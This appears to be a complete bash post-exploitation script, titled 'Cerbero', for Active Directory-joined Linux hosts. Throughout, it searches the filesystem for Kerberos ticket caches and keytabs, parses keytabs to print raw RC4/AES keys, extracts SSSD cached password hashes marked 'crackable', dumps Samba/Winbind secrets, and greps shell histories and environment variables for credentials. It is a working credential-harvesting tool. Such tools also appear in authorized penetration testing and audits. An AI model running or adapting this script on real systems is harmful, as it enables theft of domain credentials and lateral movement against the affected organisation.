#!/bin/bash

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[0;33m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

SSS_DB="/var/lib/sss/db"

banner() {
    echo -e "${RED}${BOLD}"
    echo "   ____          _                    "
    echo "  / ___|___ _ __| |__   ___ _ __ ___  "
    echo " | |   / _ \ '__| '_ \ / _ \ '__/ _ \ "
    echo " | |__|  __/ |  | |_) |  __/ | | (_) |"
    echo "  \____\___|_|  |_.__/ \___|_|  \___/ "
    echo -e "${NC}${CYAN}  Enumeration script for AD-joined Linux hosts${NC}"
    echo -e "${CYAN}  host: $(hostname -f 2>/dev/null || hostname)   user: $(id -un) ($(id -u))${NC}\n"
}

section() { echo -e "\n${YELLOW}${BOLD}[*] $1${NC}"; }
found() { echo -e "${GREEN}[FOUND] $1${NC}"; }
hit() { echo -e "${RED}${BOLD}[!] $1${NC}"; }

have() { command -v "$1" >/dev/null 2>&1; }

tohex() {
    if have xxd; then xxd -p "$1" 2>/dev/null | tr -d '\n'
    elif have od; then od -An -v -tx1 "$1" 2>/dev/null | tr -d ' \n'
    elif have hexdump; then hexdump -ve '1/1 "%02x"' "$1" 2>/dev/null
    fi
}

etype_name() {
    case "$1" in
        23) echo "rc4-hmac(NTLM)";;
        18) echo "aes256-cts";;
        17) echo "aes128-cts";;
        16) echo "des3-cbc-sha1";;
        20) echo "aes256-sha384";;
        19) echo "aes128-sha256";;
        1|2|3) echo "des-cbc";;
        *)  echo "etype-$1";;
    esac
}

hex2ascii() {
    if have xxd; then printf '%s' "$1" | xxd -r -p 2>/dev/null
    else printf '%b' "$(printf '%s' "$1" | sed 's/\(..\)/\\x\1/g')"; fi
}

keytab_hashes() {
    local kt="$1" hex len ver pos sizehex raw size entry_end count realm_len realm comps i clen c et kl key princ out=""
    [ -r "$kt" ] || return
    hex=$(tohex "$kt"); [ -n "$hex" ] || return
    len=${#hex}
    ver=${hex:0:4}
    if [ "$ver" != "0502" ]; then echo -e "    ${YELLOW}unsupported keytab version ${ver}${NC}"; return; fi
    pos=4
    while [ $((pos + 8)) -le "$len" ]; do
        sizehex=${hex:pos:8}; pos=$((pos+8))
        raw=$((16#$sizehex))
        if [ "$raw" -ge 2147483648 ]; then size=$((raw-4294967296)); else size=$raw; fi
        if [ "$size" -le 0 ]; then pos=$((pos + (-size)*2)); continue; fi
        entry_end=$((pos + size*2))
        [ "$entry_end" -le "$len" ] || break
        count=$((16#${hex:pos:4})); pos=$((pos+4))
        realm_len=$((16#${hex:pos:4})); pos=$((pos+4))
        realm=$(hex2ascii "${hex:pos:realm_len*2}"); pos=$((pos+realm_len*2))
        comps=""; i=0
        while [ "$i" -lt "$count" ]; do
            clen=$((16#${hex:pos:4})); pos=$((pos+4))
            c=$(hex2ascii "${hex:pos:clen*2}"); pos=$((pos+clen*2))
            if [ -z "$comps" ]; then comps="$c"; else comps="$comps/$c"; fi
            i=$((i+1))
        done
        pos=$((pos+8))
        pos=$((pos+8))
        pos=$((pos+2))
        et=$((16#${hex:pos:4})); pos=$((pos+4))
        kl=$((16#${hex:pos:4})); pos=$((pos+4))
        key=${hex:pos:kl*2}
        princ="${comps}@${realm}"
        out="${out}${princ}|$(etype_name "$et")|${key}"$'\n'
        pos=$entry_end
    done
    printf '%s' "$out" | sort -u | while IFS='|' read -r princ et key; do
        [ -n "$key" ] || continue
        case "$et" in
            rc4-hmac*) echo -e "    ${RED}${BOLD}${princ}${NC}  ${RED}${et} : ${key}${NC}";;
            *)         echo -e "    ${CYAN}${princ}${NC}  ${et} : ${key}";;
        esac
    done
}

extract_hashes_tdbdump() {
    local db="$1"
    tdbdump "$db" 2>/dev/null | perl -0777 -ne '
        while (/data\(\d+\)\s*=\s*"(.*?)"\s*\n\}/gs) {
            my $r = $1;
            next unless $r =~ /cachedPassword/;
            my ($n) = $r =~ /name=([^,\\"]+)/;
            my ($h) = $r =~ /(\$[0-9a-z]+\$[^\\"\x00\s]+)/;
            print "$n:$h\n" if $n && $h;
        }
    ' 2>/dev/null | sort -u
}

banner

section "Searching for ccache files"
find / -type f \( -name "*.ccache" -o -name "krb5cc_*" -o -name "krb5cc" \) 2>/dev/null | while read -r f; do
    found "$f"
    ls -la "$f" 2>/dev/null
    klist -c "$f" 2>/dev/null
    echo "---"
done

section "Searching for keytab files"
find / -type f \( -name "*.keytab" -o -name "krb5.keytab" -o -name "*.kt" \) 2>/dev/null | while read -r f; do
    found "$f"
    ls -la "$f" 2>/dev/null
    klist -ke "$f" 2>/dev/null
    keytab_hashes "$f"
    echo "---"
done

section "SSSD configuration"
find /etc -name "sssd.conf" -type f 2>/dev/null | while read -r f; do
    found "$f"
    grep -iE "ldap_default_authtok|krb5_keytab|ldap_default_bind_dn|ad_hostname|ad_domain|krb5_realm|bindpw|authtok|ldap_uri|access_provider|ad_access_filter|simple_allow_groups" "$f" 2>/dev/null
    echo "---"
done
find /etc/sssd/conf.d -type f 2>/dev/null | while read -r f; do
    found "$f"
    grep -iE "authtok|bindpw|bind_dn|realm|keytab" "$f" 2>/dev/null
done

section "SSSD cached password hashes (crackable)"
if ! have tdbdump; then
    hit "tdbdump not found, cannot parse the SSSD cache on this host"
    echo -e "${CYAN}    move $SSS_DB/cache_*.ldb to a host with tdb-tools and run: tdbdump cache_*.ldb | grep cachedPassword${NC}"
else
    for db in "$SSS_DB"/cache_*.ldb; do
        [ -e "$db" ] || continue
        [ -r "$db" ] || { hit "cannot read $db (need root)"; continue; }
        mapfile -t entries < <(extract_hashes_tdbdump "$db")
        n=${#entries[@]}
        if [ "$n" -gt 0 ]; then
            echo -e "${CYAN}${BOLD}### $n hash(es) in $db ###${NC}"
            for e in "${entries[@]}"; do
                echo -e "Account:  ${GREEN}${e%%:*}${NC}"
                echo -e "Hash:     ${RED}${e#*:}${NC}"
            done
            echo ""
        fi
    done
fi

section "SSSD secrets and LDB artifacts"
find "$SSS_DB" /var/lib/sss/secrets -type f \( -name "*.ldb" -o -name "secrets.ldb" \) 2>/dev/null | while read -r f; do
    [ -r "$f" ] || { hit "cannot read $f (need root)"; continue; }
    found "$f"
    strings "$f" 2>/dev/null | grep -iE "ldap_default_authtok|bindpw|userPassword|secret|AES|arcfour" | sort -u | head
    echo "---"
done

section "SSSD config and timestamp DBs"
for f in "$SSS_DB"/config.ldb "$SSS_DB"/sssd.ldb "$SSS_DB"/timestamps_*.ldb; do
    [ -e "$f" ] || continue
    [ -r "$f" ] && found "$f" && strings "$f" 2>/dev/null | grep -iE "krb5_store_password_if_offline|ldap_uri|ad_server|cache_credentials" | sort -u | head
done

section "SSSD GPO cache"
find "$SSS_DB"/../gpo_cache -type f 2>/dev/null | while read -r f; do found "$f"; done

section "Kerberos configuration"
cat /etc/krb5.conf 2>/dev/null
find /etc/krb5.conf.d -type f 2>/dev/null -exec cat {} \;

section "Kerberos environment variables"
env | grep -iE "KRB5CCNAME|KRB5_KTNAME|KRB5_CONFIG|KRB5RCACHETYPE|KRB5_TRACE" 2>/dev/null

section "Cached tickets in home/tmp/shm"
find /home /root /tmp /var/tmp /dev/shm -maxdepth 4 -type f \( -name "krb5cc*" -o -name "*.ccache" \) 2>/dev/null | while read -r f; do
    found "$f"
    ls -la "$f" 2>/dev/null
    klist -c "$f" 2>/dev/null | grep -iE "Default principal|krbtgt|Expires"
    echo "---"
done

section "KCM credential cache sockets"
find /var/run /run -name "*kcm*" 2>/dev/null
find /var/run /run -name ".heim_org.h5l.kcm-socket" -type s 2>/dev/null

section "PAM Kerberos integration"
grep -rE "pam_krb5|pam_sss|pam_winbind" /etc/pam.d/ 2>/dev/null

section "Samba / Winbind secrets"
find /etc/samba /var/lib/samba -name "*.tdb" -type f 2>/dev/null | while read -r f; do
    [ -r "$f" ] || continue
    found "$f"
    tdbdump "$f" 2>/dev/null | grep -iE "password|secret|NTHASH|LMHASH|SECRETS/MACHINE" | head
    echo "---"
done

section "Active Kerberos tickets"
klist 2>/dev/null
klist -A 2>/dev/null

section "Kerberos command history"
find /root /home -maxdepth 3 -name ".bash_history" -type f 2>/dev/null | while read -r h; do
    [ -r "$h" ] || continue
    grep -iE "kinit|klist|kadmin|ktutil|kpasswd|kvno|adcli|realm|net ads|getTGT|certipy|bloodyAD" "$h" 2>/dev/null | sed "s#^#  ($h) #"
done

section "Realm / domain membership"
realm list 2>/dev/null
adcli info "$(realm list 2>/dev/null | head -1)" 2>/dev/null
net ads info 2>/dev/null

section "NSS configuration"
grep -E "sss|winbind" /etc/nsswitch.conf 2>/dev/null

section "GSSProxy and oddjob configuration"
find /etc -name "gssproxy*" -type f 2>/dev/null -exec cat {} \;
find /etc -name "oddjob*" -type f 2>/dev/null -exec cat {} \;

section "PKINIT certificates and private keys"
find /etc /var/lib/sss -type f \( -name "*.pem" -o -name "*.crt" -o -name "*.cert" -o -name "*.p12" -o -name "*.pfx" -o -name "*.key" \) 2>/dev/null

section "Sensitive directory permissions"
for d in /etc/sssd "$SSS_DB" /var/lib/sss/secrets /var/lib/sss/keytabs /etc/krb5 /var/kerberos; do
    ls -la "$d" 2>/dev/null
done

section "SUDO Kerberos references"
grep -rE "krb5|pam_sss" /etc/sudoers /etc/sudoers.d/ 2>/dev/null

section "Environment secrets"
env | grep -iE "pass|secret|token|key|auth|cred" 2>/dev/null

echo -e "\n${GREEN}${BOLD}[+] Enumeration complete${NC}"
